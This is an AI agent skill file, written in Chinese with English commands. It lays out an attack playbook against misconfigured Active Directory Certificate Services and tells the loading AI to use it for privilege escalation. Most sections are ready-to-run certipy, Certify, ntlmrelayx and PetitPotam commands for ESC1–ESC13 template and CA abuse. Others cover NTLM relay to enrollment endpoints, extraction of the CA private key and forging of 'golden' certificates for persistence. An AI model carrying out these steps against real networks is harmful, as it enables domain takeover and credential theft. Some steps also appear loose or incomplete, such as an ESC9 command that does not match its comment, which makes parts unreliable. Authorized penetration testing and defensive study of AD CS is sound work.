---
name: active-directory-certificate-services
description: >-
  AD 证书服务攻击手册。在针对错误配置的 AD CS 进行权限提升时使用，包括 ESC1-ESC13 模板滥用、到注册端点的 NTLM 中继、CA 官员滥用以及基于证书的持久化。
---

# SKILL：AD CS 攻击手册 — 专家指南

> **AI 加载指令**：专家级 AD CS（Active Directory Certificate Services，活动目录证书服务）攻击技术。涵盖 ESC1 到 ESC13、基于证书的持久化、到注册端点的 NTLM 中继以及 CA 错误配置。基础模型会遗漏注册前提链和 ESC 条件组合。

## 0. 相关路由

深入之前，考虑加载：

- [active-directory-acl-abuse](../active-directory-acl-abuse/SKILL.md) 用于可促成 ESC4（模板修改）的基于 ACL 的攻击
- [active-directory-kerberos-attacks](../active-directory-kerberos-attacks/SKILL.md) 用于获得证书后的 Kerberos 技术
- [ntlm-relay-coercion](../ntlm-relay-coercion/SKILL.md) 用于 ESC8（到 HTTP 注册端点的中继）
- [windows-lateral-movement](../windows-lateral-movement/SKILL.md) 用于使用所获证书进行横向移动

### 高级参考

当你需要以下内容时，也请加载 [ADCS_ESC_MATRIX.md](./ADCS_ESC_MATRIX.md)：
- 带条件、影响和工具命令的 ESC1–ESC13 速查表
- 每种 ESC 变体的一行式利用命令
- 每种技术的检测指标

---

## 1. AD CS 架构概览

```
Certificate Authority (CA)
│
├── Enterprise CA (AD-integrated, issues certs based on templates)
│   ├── Certificate Templates (define who can enroll, what EKUs, subject settings)
│   ├── Enrollment endpoints: HTTP (certsrv), RPC, DCOM
│   └── Published in AD: CN=Public Key Services,CN=Services,CN=Configuration
│
├── Template Key Settings:
│   ├── Subject Alternative Name (SAN): who the cert represents
│   ├── Extended Key Usage (EKU): what the cert allows
│   ├── Enrollment permissions: who can request
│   └── Issuance requirements: manager approval, authorized signatures
│
└── Certificate → Kerberos Auth Flow:
    User presents cert → PKINIT → KDC verifies → issues TGT
```

---

## 2. 枚举

```bash
# Certipy (recommended — comprehensive)
certipy find -u user@domain.com -p password -dc-ip DC_IP -stdout
certipy find -u user@domain.com -p password -dc-ip DC_IP -vulnerable -stdout

# Certify (from Windows)
Certify.exe find
Certify.exe find /vulnerable
Certify.exe cas                    # Enumerate CAs

# Manual LDAP query for templates
ldapsearch -H ldap://DC_IP -D "user@domain.com" -w password \
  -b "CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=com" \
  "(objectClass=pKICertificateTemplate)" cn msPKI-Certificate-Name-Flag pKIExtendedKeyUsage
```

---

## 3. ESC1 — 注册者提供主题

**条件**：模板允许注册者指定 Subject Alternative Name（SAN）+ 客户端认证 EKU + 低权限注册。

```bash
# Certipy
certipy req -u user@domain.com -p password -ca CA-NAME -target CA_HOST \
  -template VulnTemplate -upn administrator@domain.com

# Certify (Windows)
Certify.exe request /ca:CA-NAME /template:VulnTemplate /altname:administrator

# Authenticate with certificate
certipy auth -pfx administrator.pfx -dc-ip DC_IP
# → NT hash of administrator
```

---

## 4. ESC2 — ANY PURPOSE EKU

**条件**：模板具有 “Any Purpose” EKU 或无 EKU（从属 CA 证书）+ 低权限注册。

```bash
# Same as ESC1 exploitation
certipy req -u user@domain.com -p password -ca CA-NAME -target CA_HOST \
  -template AnyPurposeTemplate -upn administrator@domain.com
```

---

## 5. ESC3 — 注册代理

**条件**：模板允许注册代理证书 + 另一个模板允许代表他人注册。

```bash
# Step 1: Request enrollment agent cert
certipy req -u user@domain.com -p password -ca CA-NAME -target CA_HOST \
  -template EnrollmentAgent

# Step 2: Use enrollment agent cert to request on behalf of admin
certipy req -u user@domain.com -p password -ca CA-NAME -target CA_HOST \
  -template UserTemplate -on-behalf-of 'DOMAIN\administrator' -pfx enrollmentagent.pfx

# Authenticate
certipy auth -pfx administrator.pfx -dc-ip DC_IP
```

---

## 6. ESC4 — 模板 ACL 错误配置

**条件**：低权限用户对证书模板对象拥有写权限。

```bash
# Modify template to become ESC1 vulnerable
# Using Certipy:
certipy template -u user@domain.com -p password -template VulnTemplate \
  -save-old -dc-ip DC_IP

# Template is now ESC1 → exploit as ESC1
certipy req -u user@domain.com -p password -ca CA-NAME -target CA_HOST \
  -template VulnTemplate -upn administrator@domain.com

# Restore original template (cleanup)
certipy template -u user@domain.com -p password -template VulnTemplate \
  -configuration old_config.json -dc-ip DC_IP
```

---

## 7. ESC6 — EDITF_ATTRIBUTESUBJECTALTNAME2

**条件**：CA 启用了 `EDITF_ATTRIBUTESUBJECTALTNAME2` 标志 → 任何模板都会变成 ESC1。

```bash
# Check if flag is set
certutil -config "CA_HOST\CA-NAME" -getreg policy\EditFlags

# Exploit: request any template with SAN
certipy req -u user@domain.com -p password -ca CA-NAME -target CA_HOST \
  -template User -upn administrator@domain.com
```

---

## 8. ESC7 — CA 官员 / 管理器权限

**条件**：用户在 CA 上拥有 ManageCA 或 ManageCertificates 权限。

```bash
# With ManageCA: enable SubCA template (always allows SAN)
certipy ca -u user@domain.com -p password -ca CA-NAME -dc-ip DC_IP \
  -enable-template SubCA

# Request SubCA cert with admin SAN (will be denied — "pending")
certipy req -u user@domain.com -p password -ca CA-NAME -target CA_HOST \
  -template SubCA -upn administrator@domain.com

# With ManageCertificates: approve the pending request
certipy ca -u user@domain.com -p password -ca CA-NAME -dc-ip DC_IP \
  -issue-request REQUEST_ID

# Retrieve the issued certificate
certipy req -u user@domain.com -p password -ca CA-NAME -target CA_HOST \
  -retrieve REQUEST_ID
```

---

## 9. ESC8 — 到 HTTP 注册的 NTLM 中继

**条件**：CA 拥有 HTTP 注册端点（certsrv）且未强制使用 HTTPS。

```bash
# Setup relay to enrollment endpoint
ntlmrelayx.py -t http://CA_HOST/certsrv/certfnsh.asp -smb2support --adcs --template DomainController

# Coerce DC authentication (PetitPotam, PrinterBug, etc.)
PetitPotam.py RELAY_HOST DC01.domain.com

# DC authenticates → relay → certificate issued for DC01$
# Authenticate with certificate
certipy auth -pfx dc01.pfx -dc-ip DC_IP
# → DC01$ hash → DCSync
```

---

## 10. ESC9-ESC13 — 较新的发现

### ESC9：无安全扩展（StrongCertificateBindingEnforcement = 0/1）

当设置了 `CT_FLAG_NO_SECURITY_EXTENSION` 时，弱证书映射允许身份冒充。

```bash
# Change victim's UPN to admin, request cert, change back
certipy shadow auto -u attacker@domain.com -p pass -account victim -dc-ip DC_IP
```

### ESC10：弱证书映射（基于注册表）

与 ESC9 类似，但利用 DC 上的 `CertificateMappingMethods` 注册表值。

### ESC11：到 RPC 注册的 NTLM 中继

将 NTLM 中继到 CA 的 RPC 接口（未设置 IF_ENFORCEENCRYPTICERTREQUEST）。

```bash
ntlmrelayx.py -t "rpc://CA_HOST" -rpc-mode ICPR -icpr-ca-name "CA-NAME" \
  -smb2support --adcs --template DomainController
```

### ESC13：OID 组链接（颁发策略）

模板的颁发策略 OID 链接到一个组 → 证书会授予该组成员身份。

```bash
certipy req -u user@domain.com -p pass -ca CA-NAME -target CA_HOST \
  -template ESC13Template
# Certificate grants membership in linked group
```

---

## 11. 基于证书的持久化

### 黄金证书

拥有 CA 私钥 → 伪造任意证书。

```bash
# Extract CA private key (requires admin on CA server)
certipy ca -backup -u admin@domain.com -p password -ca CA-NAME -target CA_HOST

# Forge certificate for any user
certipy forge -ca-pfx ca.pfx -upn administrator@domain.com -subject "CN=Administrator,CN=Users,DC=domain,DC=com"

# Authenticate with forged cert
certipy auth -pfx forged.pfx -dc-ip DC_IP
```

**持久化**：在 CA 证书过期或 CA 私钥被轮换之前一直有效。

### ForgeCert（Windows）

```cmd
ForgeCert.exe --CaCertPath ca.pfx --CaCertPassword "pass" --Subject "CN=User" \
  --SubjectAltName "administrator@domain.com" --NewCertPath forged.pfx --NewCertPassword "pass"
```

---

## 12. AD CS 攻击决策树

```
Targeting AD CS
│
├── Enumerate: certipy find -vulnerable
│
├── Vulnerable template found?
│   ├── Enrollee can set SAN + Client Auth EKU?
│   │   └── ESC1 → request cert with admin UPN (§3)
│   ├── Any Purpose EKU?
│   │   └── ESC2 → same as ESC1 (§4)
│   ├── Enrollment Agent template available?
│   │   └── ESC3 → enroll as agent, then on-behalf-of (§5)
│   └── OID group link in issuance policy?
│       └── ESC13 → request cert for group membership (§10)
│
├── Write access to template?
│   └── ESC4 → modify template to ESC1 condition (§6)
│
├── CA misconfiguration?
│   ├── EDITF_ATTRIBUTESUBJECTALTNAME2 flag?
│   │   └── ESC6 → any template becomes ESC1 (§7)
│   ├── ManageCA / ManageCertificates permission?
│   │   └── ESC7 → enable SubCA template, approve requests (§8)
│   └── HTTP enrollment without HTTPS?
│       └── ESC8 → NTLM relay to certsrv (§9)
│
├── Weak certificate mapping on DC?
│   ├── StrongCertificateBindingEnforcement < 2?
│   │   └── ESC9 → UPN manipulation + cert request (§10)
│   └── CertificateMappingMethods misconfigured?
│       └── ESC10 → similar UPN abuse (§10)
│
├── RPC enrollment without encryption?
│   └── ESC11 → NTLM relay to RPC (§10)
│
└── Already CA admin?
    └── Golden certificate for persistence (§11)
```
